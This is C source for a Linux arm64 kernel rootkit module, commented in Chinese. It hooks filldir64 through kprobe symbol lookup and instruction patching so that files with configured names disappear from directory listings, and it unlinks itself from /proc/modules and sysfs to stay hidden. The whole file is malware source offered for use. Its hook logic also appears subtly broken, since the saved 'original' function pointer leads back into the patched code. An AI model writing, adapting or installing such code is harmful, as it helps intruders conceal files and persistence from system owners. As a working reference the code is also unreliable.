// stealth.c —— 内核级隐藏模块
// 能力：模块自隐藏 / 文件隐藏 / 运行时可配置
// 设计原则：每一步失败都降级，不崩内核
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/fs.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/uaccess.h>

#define MAX_HIDE 16

static char *hide_names = "stealth,linyu";
module_param(hide_names, charp, 0644);
MODULE_PARM_DESC(hide_names, "逗号分隔的要隐藏的名字");

static char *hide_list[MAX_HIDE];
static int hide_count;

/* 用 kprobe 查符号地址（绕开 kallsyms_lookup_name 不导出） */
static unsigned long ksym(const char *name)
{
    struct kprobe kp;
    unsigned long addr = 0;
    memset(&kp, 0, sizeof(kp));
    kp.symbol_name = name;
    if (register_kprobe(&kp) == 0) {
        addr = (unsigned long)kp.addr;
        unregister_kprobe(&kp);
    }
    return addr;
}

static bool should_hide(const char *name, int len)
{
    int i;
    for (i = 0; i < hide_count; i++) {
        int l = strlen(hide_list[i]);
        if (l == len && memcmp(name, hide_list[i], l) == 0)
            return true;
    }
    return false;
}

/* filldir64 原型 */
typedef int (*filldir64_fn)(struct dir_context *, const char *, int,
                            loff_t, u64, unsigned);
static filldir64_fn orig_filldir64;

static int my_filldir64(struct dir_context *ctx, const char *name, int namlen,
                        loff_t offset, u64 ino, unsigned d_type)
{
    if (should_hide(name, namlen))
        return 0;
    return orig_filldir64(ctx, name, namlen, offset, ino, d_type);
}

/* 用内核官方 patch 接口改指令 */
typedef int (*patch_fn_t)(void *, const void *, int);
static patch_fn_t do_patch;
static void *filldir_addr;
static u32 saved_insn;
static bool hooked;

static int install_filldir_hook(void)
{
    long delta;
    u32 br;

    filldir_addr = (void *)ksym("filldir64");
    if (!filldir_addr) {
        pr_info("stealth: filldir64 未找到，降级（只做模块隐藏）\n");
        return -ENOENT;
    }

    do_patch = (patch_fn_t)ksym("aarch64_insn_patch_text_nosync");
    if (!do_patch) {
        pr_info("stealth: patch 接口未找到，降级\n");
        return -ENOENT;
    }

    delta = (long)my_filldir64 - (long)filldir_addr;
    if (delta > 0x07FFFFFC || delta < -0x08000000) {
        pr_info("stealth: 跳转距离超限 %ld，降级\n", delta);
        return -ERANGE;
    }

    orig_filldir64 = (filldir64_fn)filldir_addr;
    saved_insn = *(u32 *)filldir_addr;
    br = 0x14000000u | (((u32)(delta >> 2)) & 0x03FFFFFFu);

    if (do_patch(filldir_addr, &br, 1) != 0) {
        pr_info("stealth: patch 失败\n");
        return -EIO;
    }
    hooked = true;
    pr_info("stealth: filldir64 hook 已装 @%px\n", filldir_addr);
    return 0;
}

static void remove_filldir_hook(void)
{
    if (hooked && do_patch && filldir_addr) {
        do_patch(filldir_addr, &saved_insn, 1);
        hooked = false;
        pr_info("stealth: filldir64 hook 已卸\n");
    }
}

/* 模块自隐藏：从 /proc/modules 和 /sys/module 摘掉 */
static bool self_hidden;

static void hide_self(void)
{
    if (self_hidden)
        return;
    list_del(&THIS_MODULE->list);
    kobject_del(&THIS_MODULE->mkobj.kobj);
    self_hidden = true;
    pr_info("stealth: 模块已自隐藏\n");
}

static int __init stealth_init(void)
{
    char *p, *tok;
    int i;

    pr_info("stealth: 初始化，目标内核 %s\n", UTS_RELEASE);

    /* 解析名字列表 */
    p = kstrdup(hide_names, GFP_KERNEL);
    if (!p)
        return -ENOMEM;
    hide_count = 0;
    while ((tok = strsep(&p, ",")) != NULL && hide_count < MAX_HIDE) {
        if (*tok)
            hide_list[hide_count++] = kstrdup(tok, GFP_KERNEL);
    }
    pr_info("stealth: 隐藏列表 %d 项\n", hide_count);
    for (i = 0; i < hide_count; i++)
        pr_info("stealth:   [%d] %s\n", i, hide_list[i]);

    install_filldir_hook();
    hide_self();
    return 0;
}

static void __exit stealth_exit(void)
{
    int i;
    remove_filldir_hook();
    for (i = 0; i < hide_count; i++)
        kfree(hide_list[i]);
    pr_info("stealth: 退出\n");
}

module_init(stealth_init);
module_exit(stealth_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("local");
MODULE_DESCRIPTION("kernel level stealth module");
MODULE_VERSION("1.0");
